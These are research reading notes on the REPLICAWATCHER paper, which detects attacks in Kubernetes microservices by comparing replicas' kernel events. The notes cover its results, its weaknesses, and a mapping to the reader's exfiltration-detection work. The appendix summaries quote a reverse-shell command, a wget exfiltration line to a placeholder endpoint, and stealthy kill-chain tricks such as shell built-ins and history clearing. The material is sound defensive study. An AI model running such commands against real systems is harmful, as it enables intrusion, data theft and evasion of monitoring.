# ReplicaWatcher: training-less anomaly detection by comparing container replicas

## Citation

- **APA:** El Khairi, A., Caselli, M., Peter, A., & Continella, A. (2024). REPLICAWATCHER: Training-less anomaly detection in containerized microservices. In *Network and Distributed System Security (NDSS) Symposium 2024*. https://doi.org/10.14722/ndss.2024.24286
- **In-text:** (El Khairi et al., 2024)
- **PDF:** `research-docs/papers/blueprint-references/16 data-exfiltration/REPLICAWATCHER- Training-less Anomaly Detection in Containerized Microservices.pdf`
- **Version:** Published (NDSS 2024 proceedings version; footer on p. 1 gives "26 February - 1 March 2024, San Diego, CA, USA", ISBN 1-891562-93-2, DOI 10.14722/ndss.2024.24286). Page numbers below are the PDF's own page numbers 1-17.
- **Cite key:** elkhairi2024replicawatcher

```bibtex
@inproceedings{elkhairi2024replicawatcher,
  author    = {El Khairi, Asbat and Caselli, Marco and Peter, Andreas and Continella, Andrea},
  title     = {{REPLICAWATCHER}: Training-less Anomaly Detection in Containerized Microservices},
  booktitle = {Network and Distributed System Security (NDSS) Symposium 2024},
  year      = {2024},
  pages     = {},
  doi       = {10.14722/ndss.2024.24286}
}
```

First author and year confirmed from p. 1: Asbat El Khairi (University of Twente), NDSS 2024.

## Why it matters for our paper (2-4 lines)

It is the reference for the mechanism side of blueprint 19 (`data_exfiltration`): it shows which kernel-level signals separate an attacked container from normal ones, and which signals are too noisy to use. Its key idea is "compare against a peer that runs the same code, not against a trained baseline". That matches our blueprint style (rules, no training) but uses a different reference (replicas instead of a normal run). Useful in related work (kernel/syscall anomaly detection in microservices) and in the discussion of why our exfiltration blueprint is volume-based while this paper rejects volume features.

## At a glance

| Item | Detail |
| --- | --- |
| Type | Method + empirical evaluation (security / host intrusion detection) |
| Data source | Kernel events from Sysdig with a custom Chisel (Lua) script (p. 3, 5) |
| Scope (country, system, domain) | Kubernetes (GKE) microservices: a 7-service "homebrew" e-commerce app plus Google Online Boutique (GOB) (p. 6) |
| Period | Motivation study: 10 cart versions over 9 months (p. 2). Evaluation dataset: about six days of monitoring (p. 6) |
| Sample size (N, unit) | Preliminary: 44,000 logs (about 13 days) (p. 3). Evaluation: 15,000 normal + 3,750 attack snapshots of 30 s (p. 6). Evasion: 3,690 snapshots (p. 10) |
| Main method | Per 30 s snapshot, compute each replica's Jaccard dissimilarity against its sibling replicas on 10 set-valued features (syscall names, syscall categories, directories, filenames, file operation, process name, cmdline, cwd, executable, args); flag if Euclidean distance of the vector from the origin exceeds a threshold (p. 4-6) |
| Evaluation (metric, baseline) | ROC/AUC, precision, recall, F1, accuracy at threshold 0.3; baselines STIDE-BoSC, CHIDS, CDL (trained) (p. 6-9) |
| Main finding (one line, with number) | Without any training, average precision 0.9248 and recall 0.9813 at threshold 0.3 (p. 8; the abstract says 91.08% / 98.35%, p. 1), and false-positive rate stays flat after image/package/code updates where trained baselines jump to near 100% FPR (Fig. 7, p. 8) |

## Section-by-section notes

### Abstract (p. 1)
- Anomaly IDSs need a baseline of "normal", and baselines age, especially in microservices where normal changes often.
- Idea: replicas of the same container do the same work, so an attacked replica stands out against its siblings. No training needed.
- Claims: robust to normality shifts, comparable to trained tools, average precision 91.08% and recall 98.35% (p. 1).

### I. Introduction (p. 1-2)
- Context: 83% of CNCF survey respondents use Kubernetes in production (p. 1). Falco is the industry rule-based tool (p. 1).
- Prior academic work uses syscalls: n-gram windows [1], ML on syscall frequencies [33], graph + ML on syscall context [14] (p. 1). All need a training baseline.
- Two challenges for a training-less design (p. 2): background noise between replicas (load, user mix), and processing overhead.
- Contributions: the concept of training-less detection, the tool, an evaluation on 13 attack scenarios over two platforms (p. 2). Tool is open source at github.com/utwente-scs/Replicawatcher (p. 2).

### II. Motivation (p. 2-3)
- They ran the GOB cart service across its last ten versions over nine months, three hours per version, and recorded syscalls the new version ran that the old one did not (p. 2).
- Fig. 1 (seen as image, p. 2): almost every version adds 0 or 1 unseen syscall. Small, but enough to trip a strict syscall-set model.
- Fig. 2 (p. 2): cart 0.6.0 to 0.7.0 adds `getrlimit` because of a .NET SDK update (7.0.201 to 7.0.302) and a grpc_health_probe update (0.4.15 to 0.4.18).
- Point: an ordinary update looks like an anomaly to a trained detector. Replicas update together, so comparing replicas cancels this out (p. 3).

### III. Preliminary Assessment (p. 3-4)
- Setup: every GOB service with four replicas, load generator varying traffic, wait times and input sizes; kernel events captured with Sysdig + Chisel at windows of 5, 10, 30 and 60 s; 1,000 logs per service per window, 44,000 logs total, about 13 days (p. 3).
- Feature families (p. 3): syscalls (frequency, failed frequency, names, categories, max latency, max delta time); file descriptors (frequency, directories, filenames, file operation, max buffer length, client IP, client port); processes (name, cmdline, cwd, executable, args). Full list with security rationale in Table XI (p. 17).
- Dissimilarity (p. 3): for set features, 1 minus mean pairwise Jaccard similarity (Eq. 1). For numeric features, standard deviation after min-max normalisation across replicas (Eq. 2).
- Result (Table I, p. 4, seen as image): all count/size/time features stay near 0.5 dissimilarity at every window (for example syscall frequency 0.524 at 30 s, max buffer length 0.459, FD frequency 0.488), and client port is always 1.000. Set features of names drop fast with longer windows: syscall type 0.501 at 5 s to 0.131 at 30 s; directory 1.000 at 5 s to 0.025 at 30 s.
- Choice (p. 4): 30 s window, keep features with max dissimilarity below 0.2. Selected (bold in Table I): syscall type, syscall category, directory, filename, file operation, proc, cmdline, cwd, executable, args. So 10 features, all set-valued.
- The authors themselves note feature selection used only GOB normal behaviour (p. 4).

### IV. Threat Model (p. 4)
- Kubernetes deployments with replicas; all replicas run the same version and update together; all replicas get traffic continuously (idle replicas would be scaled down) (p. 4).
- In scope: remote network-triggered control-flow hijacking: authentication bypass, directory traversal, file inclusion, command injection (p. 4).
- Assumes the attacker cannot hit all replicas identically at the same time (p. 4).
- Out of scope: attacks invisible at the syscall interface, side channels, hardware attacks, **resource exhaustion, network flooding**, spoofing, insider/physical access (p. 4). Sysdig runs as a privileged DaemonSet; tampering needs container escape, which is out of scope (p. 4).

### V. Approach (p. 4-6)
- Fig. 3 (p. 5, seen as image): three phases. (A) Event chunking into 30 s snapshots. (B) Event encoding: one dissimilarity vector per replica. (C) Anomaly detection by distance from the origin.
- Snapshot length trade-off (p. 5): shorter gives more attack lead time but more false alarms from replica noise; 30 s chosen from Table I.
- Encoding (Eq. 3, p. 5): DS for replica i on feature k = 1 minus mean Jaccard similarity to each other replica. Vector of 10 scores.
- Detection (p. 5-6): Euclidean distance of the vector from [0,...,0]; thresholds 0.1 to 1.0 step 0.1; above threshold, the snapshot is anomalous. Replicas are compared only within the same microservice (p. 5).

### VI. Evaluation (p. 6-11)

**A. Dataset and setup (p. 6).** Homebrew app with seven services in different stacks (PHP-CGI, PHP-IMAP, PHP-FPM, CouchDB, PHP-Apache, Ruby on Rails, MySQL, Redis; Table XII, p. 17) with planted vulnerable libraries, plus GOB with three injected vulnerabilities. Table II (p. 6) lists 15 scenarios. Two-node GKE cluster, e2-standard-4 (4 vCPU, 16 GB). Replicas per service: 2 to 6. Normal mode: 30 to 50 users; attack mode adds one attacker user. Per vulnerable service: 1,000 normal and 250 attack snapshots, split evenly over 2-6 replicas (Table III: 200 normal, 50 attack per replica count). Total 15,000 normal, 3,750 attack snapshots, about six days (p. 6).

**B. Baselines (p. 6).** STIDE-BoSC (bags of syscalls in windows of 10, mismatch count threshold), CHIDS (syscall-sequence graph + autoencoder, by the same first author, [14]), CDL (syscall frequency vectors + autoencoder).

**C. Robustness against normality drifts (p. 6-8).**
- Base OS update (php buster to bullseye): glibc 2.28 to 2.31 replaces `nanosleep` with `clock_nanosleep` (Fig. 4, p. 7).
- Dependency update (Puma 3.x to 5.5): `select` replaced by `epoll_wait`, `epoll_ctl`, `ppoll` (Fig. 5, p. 7). Note: text says "3.2" but the figure header says "puma 3.11".
- App code update (Signup calls the Google Geocoding API): new `bind`, `getsockname`, `sendto`, `recvmsg` (Fig. 6, p. 7).
- Fig. 7 (p. 8, seen as image): CHIDS and STIDE-BoSC FPR goes to about 1.0 after each update. CDL keeps FPR low but its TPR is low anyway. ReplicaWatcher's FPR is roughly unchanged before/after. Read from bars: base OS case about 0.2 before and after (this is a high FPR in itself); dependency case about 0.02; application code case about 0.07.

**D. Detection capabilities (p. 7-8).**
- Fig. 8 ROC (p. 8, seen as image): AUC from 0.9479 (CVE-2012-1823) to 0.9999 (CVE-2022-24706). GOB average AUC 0.9960, homebrew 0.9827 (p. 8).
- Threshold fixed at 0.3 for all scenarios, chosen "empirically" (p. 8).
- Table IV: average precision 0.9248, recall 0.9813 (p. 8). Weak precision on PHP-LFI (0.8000), CWE-434 (0.8012), CVE-2014-6271 (0.7604). Weak recall on path traversal CVE-2018-3760 (0.8720) (p. 8-9).
- Authentication bypass (CWE-89, CWE-307) is admitted as a limitation (p. 8) and does not appear in Table IV or Fig. 8. So 13 of the 15 Table II scenarios are scored.

**E. Comparison with existing HIDSes (p. 8-9).**
- Baselines: 1,000 normal and 100 attack traces per scenario, 30 s each, 4-fold cross validation with 25:75 normal split, authors' original thresholds (p. 8).
- STIDE-BoSC: recall above 98% but FPR about 60% (p. 8).
- CHIDS: beats ReplicaWatcher on every scenario, with over 96% recall and 97% precision (p. 8; Table IV p. 9 shows many 1.0000 rows).
- CDL: recall below 50% on many scenarios (p. 8), as low as 0.02 for CWE-78 (Table IV, p. 9).
- Impact of replica count, Fig. 9 (p. 9, seen as image): TPR about 0.9 at all counts 2-6; FPR about 0.03 at 2 replicas and about 0.1 at 3-6 replicas.

**F. Ablation (p. 9-10).** Fig. 10 (p. 10, seen as image), drop one feature family at a time; AUC per threat type:
- Full system: ID 0.9792, CI 0.9842, RCE 0.9929, RPE 0.9883.
- Without file-descriptor features: ID 0.5516 (near random), RPE 0.8523. Text says 0.5735 (p. 9), figure says 0.5516.
- Without process features: CI 0.8814 (others stay above 0.98).
- Without syscall features: ID 0.9836, CI 0.9839, RCE 0.9946, RPE 0.9836. So removing syscalls changes almost nothing, and is even slightly better for ID and RCE. The authors keep syscalls for attacks like memory corruption that were not tested (p. 10).

**G. Runtime and scalability (p. 10).** All replicas of a service on one node; 8 services x 2 to 6 replicas = 16 to 48 pods. Fig. 11 (p. 10, seen as image): Chisel time about 1.1 s to 1.65 s, processing and classification about 0.5 s, total about 1.55 s to 2.2 s per snapshot ("under 2.25 seconds", p. 10). This is the time to process one 30 s snapshot. It is not the overhead on the application.

**H. Robustness against evasion (p. 10-11).**
- Command injection (CWE-78) on GOB shipping, four replicas, a four-phase kill chain: reconnaissance, preparation, exfiltration, cleanup; 8 stealthy commands per phase (Appendix B). Path traversal (CVE-2017-14849) on GOB payment with 8 requests. Intensity 1-6 commands/requests per snapshot; 3,690 snapshots (p. 10).
- Table V (p. 11, seen as image): reconnaissance with 1 command per snapshot detected 0.375 of the time, rising to 1.0 at 6. Preparation 0.75 then 1.0. **Exfiltration (wget/curl) 1.0 at every intensity.** Cleanup 0.625 then 1.0 from 4 commands. Path traversal: 0.125 at 1 request, 0.25 at 2, 1.0 from 3 up.
- Why path traversal is missed (p. 11): the payment service already reads `/etc/localtime`, so reading `/etc/passwd` only adds a new filename in an already-known directory. Small change in the vector.
- Exfiltration detected because it starts new processes (curl, wget) and new syscalls (p. 11). The authors state this only holds for their wget/curl implementation, and stealthier exfiltration can evade (p. 11, Table V note).
- Fig. 12 (p. 11, seen as image): cumulative detection probability over 8 snapshots (4 phases x 60 s). With 1 command per phase it reaches about 0.38 after reconnaissance, about 0.84 after preparation, 1.0 in exfiltration. Eq. 4 assumes snapshots are independent.

### VII. Retraining challenges and limitations (p. 11-12)
- Worked example: S1 = open, read, epoll_create, accept, close, exit (benign drift) and S2 = open, read, execve, sendto, close, exit (shellshock + exfiltration) (p. 12).
- CHIDS and STIDE-BoSC lump unseen syscalls into one bucket, so S1 and S2 look the same; you cannot retrain safely on drift without also learning the attack (p. 12).
- CDL keeps names apart but only flags frequency, so a low-volume attack like S2 passes (p. 12).
- Argument: comparing replicas avoids retraining and the poisoning risk retraining brings (p. 12).

### VIII. Discussion (p. 12-13)
- Brute force is missed: the load balancer spreads the attempts evenly over replicas (p. 12). Suggested fix: session/IP stickiness plus frequency features.
- Evasion: hit all replicas with the same input (needs replica count, which autoscaling changes), or stage the attack below the threshold (p. 12).
- Attack lead time: a 30 s window is slow; data may leave before the alert (p. 12).
- **Jaccard is symmetric, so the tool flags the snapshot but cannot say which replica is compromised** (p. 12). Left for future work.
- Rolling updates break the "same version" assumption; readiness probes can exclude unstable pods (p. 12).
- Rare maintenance tasks (for example `kubectl exec` into one pod) will look like attacks (p. 12).
- Multi-cluster heterogeneity not tested (p. 13). Threshold may need per-service tuning (p. 13). Sysdig may not run on managed node images such as GKE Autopilot / Container-Optimized OS (p. 13).

### IX. Related work (p. 13)
- Resource-usage detectors catch heavy attacks (cryptojacking) but miss light ones (p. 13).
- Rule-based tools (Falco, Aqua, NeuVector, Sysdig Secure): generic rules cause alert fatigue; custom rules need expert knowledge per service and do not scale (p. 13).
- Seccomp/AppArmor/SELinux allow-lists can block legitimate behaviour not seen during profiling (p. 13).
- Multi-version execution (N-variant systems) is the closest idea; the claim of novelty is "first training-less detector for containers" (p. 13).

### X. Conclusion (p. 13)
Restates the claims: resilient to drift, no retraining, low FPR, acceptable overhead.

### Appendix A. Case study (p. 15-16)
- ShellShock (Table VI): extra cmdline `bash -c bash -i >& /dev/tcp/IP/4444 0>&1` and `uname -r`; extra syscalls `execve`, `dup`, `pipe`, `uname`; extra category `system`.
- CouchDB RCE (Table VII): extra process `sh`, extra command `sh -c exec /bin/sh -s unix:cmd`, extra syscalls `execve`, `dup`, `pipe`.
- Path traversal CVE-2019-5418 (Table VIII): extra filename `passwd`, extra directory `/etc`.
- CouchDB privilege escalation (Table IX): extra filename `_users.couch`, extra directory `/usr/local/var/lib/couchdb`.

### Appendix B. Kill chain commands (p. 16)
- Reconnaissance with shell built-ins to avoid new processes: `echo $USER` not `whoami`, `echo ${OSTYPE}` not `uname -s`, `echo *` not `ls`, `set` not `env`, `read < /etc/passwd` not `cat` (Table X).
- Preparation: redirection into a file named `null`, then `base64` (external command) to encode.
- Exfiltration: `wget --quiet --post-file=null endpoint` or `curl` (p. 16).
- Cleanup: `history -c`, emptying files, `rm`/`unlink`.

### Appendix C-E (p. 16-17)
Table XII: service stacks. Table XIII: one-line description per CVE/CWE. Table XI: feature definitions and rationale; notably "max buffer len: a large size may indicate the reading or exfiltration of a substantial amount of data" and "FD frequency: high frequency may hint at data exfiltration attempt" (p. 17). Both of these exfiltration-relevant features were rejected as too noisy in Table I.

## Tables and figures explained

- **Table I (p. 4).** Dissimilarity is 0 when all replicas agree and 1 when they share nothing. Numbers near 0.5 for every count, size and timing feature mean that even healthy replicas disagree by about half the range on volume. So "how much" is not stable across peers; "which names" is stable once the window is 30 s or more. This is the core design fact of the paper.
- **Fig. 7 (p. 8).** Bars above zero are TPR, below zero FPR; hatched bars are after the update. The meaning: trained syscall detectors turn almost every normal snapshot into an alert after an ordinary update. ReplicaWatcher does not change, but its base-OS-case FPR of about 0.2 means one in five normal 30 s snapshots is an alert, before any update.
- **Fig. 8 / Table IV (p. 8-9).** AUC near 0.98 means the ranking of snapshots is good; the precision drop at a single threshold (0.76 for Shellshock) means the right threshold differs per service. CHIDS, a trained tool by the same group, is better on every row.
- **Fig. 9 (p. 9).** At threshold 0.3, FPR is about 0.1 for 3 or more replicas. With one snapshot every 30 s, that is roughly one false alert every 5 minutes per service. This does not sit well with the 0.92 average precision (with 250 attack and 1,000 normal snapshots and recall 0.98, FPR 0.1 would give precision around 0.71). I could not reconcile these; see weaknesses.
- **Fig. 10 (p. 10).** File-descriptor (file name, directory) features carry information disclosure detection alone. Process features carry command injection. Syscall-name features add almost nothing on these attacks.
- **Fig. 11 (p. 10).** Seconds of processing per 30 s window on the node. Grows from about 1.55 s (16 pods) to about 2.2 s (48 pods). No CPU, memory or application latency overhead is reported.
- **Table V and Fig. 12 (p. 11).** Detection rate rises with the number of attacker actions inside one window. Exfiltration via curl/wget is always caught because it spawns new processes and new socket syscalls.

## Key findings to cite (with page numbers)

- Almost every new cart version in GOB executed one previously unseen syscall (p. 2, Fig. 1).
- Count, size and timing features (syscall frequency, buffer length, latency) have about 0.5 max dissimilarity across healthy replicas, so they are too noisy for peer comparison; set features fall below 0.2 at a 30 s window (Table I, p. 4).
- Average precision 0.9248 and recall 0.9813 at threshold 0.3 over 13 scenarios (p. 8); abstract reports 91.08% and 98.35% (p. 1).
- After updates, trained detectors CHIDS and STIDE-BoSC reach near 100% FPR; ReplicaWatcher's FPR does not change (Fig. 7, p. 8).
- CHIDS (trained) outperforms ReplicaWatcher in all scenarios when no update happens (p. 8).
- Removing file-descriptor features drops information-disclosure AUC to 0.5516 (Fig. 10a, p. 10).
- Exfiltration with wget/curl detected at rate 1.0 for every intensity, but only for that implementation (Table V, p. 11).
- Under 2.25 s to process a 30 s snapshot for 48 pods (p. 10).
- The method cannot tell which replica is compromised (p. 12).

## Quotable sentences

> "Our key insight is that replicas, adopted for fault tolerance or scalability reasons, execute analogous tasks and exhibit similar behavioral patterns, which allow anomalous containers to stand out as a notable deviation from their corresponding replicas" (p. 1)

> "This is because exfiltration typically results in executing new processes and syscalls, producing a heavy footprint on the system, which our features capture." (p. 11)

> "For more stealthy exfiltration techniques, we have to realistically assume that our approach can be evaded." (p. 11)

> "Given its symmetric nature, we yield equal dissimilarity scores between a compromised and a normal replica and the other way around, complicating the identification of the compromised instance." (p. 12)

## Methodology weaknesses and things glossed over

- **Headline numbers disagree inside the paper.** Abstract and contributions: precision 91.08%, recall 98.35% (p. 1, 2). Section VI-D: 0.9248 and 0.9813 (p. 8). Ablation text: ID without FD AUC 0.5735 (p. 9); Fig. 10a: 0.5516 (p. 10). Per-threat AUCs in text (0.9771 ID, 0.9970 RCE, p. 7) differ from Fig. 10d (0.9792, 0.9929). Puma "3.2" in text vs "3.11" in Fig. 5 (p. 7).
- **Fig. 9 FPR (about 0.1) does not fit Table IV precision (about 0.92).** Not explained.
- **Threshold 0.3 chosen "empirically" on the same data it is evaluated on** (p. 8). There is no held-out split for ReplicaWatcher. AUC is threshold-free, but precision/recall are not.
- **Feature selection used only GOB normal data** (p. 4), but GOB is also one of the two evaluation platforms. Mild leakage of the platform into design choices.
- **Unequal evaluation sets.** ReplicaWatcher: 1,000 normal / 250 attack snapshots per scenario (p. 6). Baselines: 1,000 normal / 100 attack with 4-fold CV (p. 8). Different class balance changes precision and accuracy, so Table IV columns are not directly comparable.
- **Baselines' drift test (Fig. 7) uses a single update per scenario** and no mention of how many snapshots; no error bars or repeats anywhere.
- **Table IV row label "CVE-2019-19518"** looks like a typo for CVE-2019-5418 (Table II lists CVE-2019-5418 for checkout; CVE-2018-19518 appears separately). Small, but makes cross-checking hard.
- **Out-of-scope list is convenient**: resource exhaustion, flooding, brute force and authentication bypass are excluded or failed (p. 4, 8, 12). Volume-type attacks are exactly what this design cannot see.
- **Overhead claim "negligible"** (p. 2) is supported only by processing time per window (Fig. 11). Sysdig's probe overhead on the application (CPU, request latency) is not measured.
- **Exfiltration result depends on new processes.** In-process exfiltration (the compromised service sends data over its own existing socket, same syscalls, same files) would add no new names and is not tested. The authors say so (p. 11).
- **Load balancing assumption.** Replicas must get similar traffic. With 3 or more replicas FPR rises because replicas serve different user subsets (p. 9).
- Only two small apps, one cluster shape (two e2-standard-4 nodes), one cloud.

## Open questions the paper leaves

- Which replica is compromised? (p. 12) — Not our problem directly, but our per-process/per-destination tool (egress.py) does name the process, which is the localisation step this method lacks.
- Can volume features be made usable (for example per-request normalised bytes) so that quiet, in-process exfiltration is caught? — Our blueprint 19 is volume-based and per process/destination; our 303-run sweep could show how noisy per-stream volume really is in a single-replica deployment.
- How does it behave without replicas (stateful services, singletons)? — Sock Shop and Train Ticket mostly run one replica per service, so our setting is exactly the one this method cannot cover; we compare against normal behaviour or fixed bars instead.
- What is the real tracing overhead of the probe? — Our LTTng overhead numbers could be set against this.
- Do the set features survive autoscaling events and rolling updates in practice? — Not answerable from our data.

## How we can use it

- **Related-work sentence (draft):** "Syscall-based detectors for containers either learn a baseline of normal behaviour (STIDE-BoSC, CDL, CHIDS) or, as in ReplicaWatcher, compare a container with its replicas to avoid retraining (El Khairi et al., 2024). Both target security anomalies and output an alert per time window; neither explains the mechanism behind the alert, which is what our blueprints encode."
- **Method to borrow:**
  - Set-difference checks ("names seen in the fault window and never in the reference") for processes, executables, cmdlines, opened directories/filenames and syscall names. Cheap, explainable, robust to load. Could be a second branch of blueprint 19 for the "spawned tool exfiltrates" case.
  - The noise lesson: volume features vary about 0.5 between healthy peers (Table I). Our blueprint already guards this with three conditions together (volume, one-way, steady) and a per-process/per-destination count.
  - 30 s windows to stabilise set features (Table I).
- **Compare with our results:** Their exfiltration detection relies on new processes (curl/wget). Our `data_exfiltration` fault is a `python3` sender at about 42 MB/s, so it is caught by volume and direction, not by new names (Blueprint/latency/19_data_exfiltration/RESULTS.md). The two approaches catch different exfiltration shapes. Their threat model explicitly excludes the flooding/volume shape that ours detects.
- **Weakness or reviewer comment of ours it helps fix:**
  - A reviewer may ask "why not a learned or peer-based anomaly detector?" This paper shows trained syscall detectors break after routine updates (Fig. 7), which supports our no-training, rule-based blueprints. It also shows peer comparison needs replicas, which our deployments do not have.
  - A reviewer may say our exfiltration blueprint misses quiet, low-volume exfiltration. True, and this paper is the reference for the complementary signal (new processes, new files, new socket syscalls). Say this in the limits section of blueprint 19.
  - Threshold chosen on evaluation data is the same risk we guard against with the frozen dev/test protocol; we can point to the difference.
  - (No PLAN.md ids checked; to verify.)

### Kernel events and signals a data-exfiltration blueprint should check

From the paper (p. 3, 11, 15-17), then mapped to LTTng by me (the mapping is my inference, not the paper's):

| Signal from the paper | Why (paper) | LTTng kernel events we could use |
| --- | --- | --- |
| New process name / executable / cmdline / args in the service's container (curl, wget, base64, sh, bash) | Exfiltration and command injection start external tools (p. 11, 16; Tables VI-VII) | `sched_process_fork`, `sched_process_exec` (filename), `syscall_entry_execve` (filename, argv if recorded), `sched_process_exit`; statedump `lttng_statedump_process_state` for the reference set |
| New syscall names, especially `execve`, `dup`/`dup2`, `pipe`, `socket`, `connect`, `sendto`, `uname` | Reverse shell and exfiltration signature (Table VI, p. 15; S2 example p. 12) | `syscall_entry_*` / `syscall_exit_*` per pid, compared with a normal-run set for the same process |
| New directory / filename opened (`/etc`, `passwd`, data files outside the service's usual set) | Path traversal and collection before exfiltration (Tables VIII-IX) | `syscall_entry_openat` / `syscall_exit_openat` (filename, return fd); our candidate G6 already names this |
| New FD type or new remote address/port | Table XI: "unusual addresses or ports may suggest external communication" (p. 17), though client IP/port were too noisy across replicas (Table I) | `syscall_entry_connect` (uservaddr), `inet_sock_set_state` if enabled, `net_dev_queue` destination (what blueprint 19 already uses) |
| Volume: buffer length of read/send, FD frequency | Paper's rationale names exfiltration (Table XI, p. 17) but rejects these features as noisy (Table I) | `syscall_*_sendto/sendmsg/write` counts and sizes, `net_dev_queue` len; our tool already uses per-stream bytes plus "nothing comes back" plus steadiness |
| Container attribution | Comparison is per microservice (p. 5) | pid to container via `pid_ns`/`cgroup_ns` contexts or statedump plus our existing pid-to-service mapping (`victim_info.py`) |

Practical rule for our blueprint: keep the volume branch (our fault shape), add a "new names" check as a supporting or alternative branch, and state in limits that in-process, low-volume exfiltration over an existing socket is seen by neither branch.

## Connection to: performance analysis with kernel tracing, observability data and agentic RCA

- Real link on data: kernel syscall/process/file events from containerised microservices, the same layer as our LTTng traces. Sysdig + Chisel here vs LTTng in ours.
- Link on design: the paper turns kernel events into a small set of explainable, set-valued features and a fixed threshold, with no training. Our blueprints do the same kind of thing as a written procedure plus tools, but for diagnosis (root cause and mechanism), not alerting.
- Link on evidence: Table I is direct evidence that per-window volume and timing features are noisy between identical healthy containers. This matters for every volume-based blueprint we have, not only exfiltration.
- No link on agents or LLMs: there is no agent, no RCA step and no explanation output.

## To verify

- Page range in the NDSS proceedings is not printed in this PDF; `pages` left empty.
- Whether the abstract numbers (91.08 / 98.35) or the Section VI-D numbers (92.48 / 98.13) are the intended headline. Check the GitHub repo or the camera-ready.
- Whether "CVE-2019-19518" in Table IV is CVE-2019-5418.
- The LTTng event names in the mapping table should be checked against `kernel_profile.sh` v5 (for example whether `inet_sock_set_state` and argv capture for `execve` are enabled).
- PLAN.md reviewer ids not checked.

## Terms

- Replica: one of several identical copies of the same container, run side by side for load sharing or fault tolerance.
- Training-less anomaly detection: spotting abnormal behaviour without first learning a model of normal behaviour; here, by comparing peers at the same moment.
- Normality drift (normality shift): a change in what "normal" looks like, for example after a software update, that makes an old baseline give false alarms.
- HIDS (host-based intrusion detection system): a security tool that watches activity on one machine, such as system calls, to detect attacks.
- Sysdig / Chisel: a kernel event capture tool for containers; a Chisel is a small Lua script that filters and summarises its events.
- Jaccard similarity: the size of the overlap of two sets divided by the size of their union; 1 means identical sets, 0 means nothing in common.
- Snapshot: in this paper, the set of all kernel events from all replicas of one service in one 30-second window.
- DaemonSet: a Kubernetes object that runs one copy of a pod on every node, used here to run the Sysdig collector everywhere.
- STIDE-BoSC: an older syscall detector that compares bags of system calls in short windows with those seen during training.
- Kill chain: a model of an attack as ordered phases, here reconnaissance, preparation, exfiltration and cleanup.
- Data exfiltration: copying data out of a system to a place the attacker controls.
- Path (directory) traversal: an attack that uses crafted paths such as "../" to read files outside the allowed folder.
- AUC (area under the ROC curve): a threshold-free score of how well a detector ranks attack windows above normal ones; 0.5 is random, 1.0 is perfect.
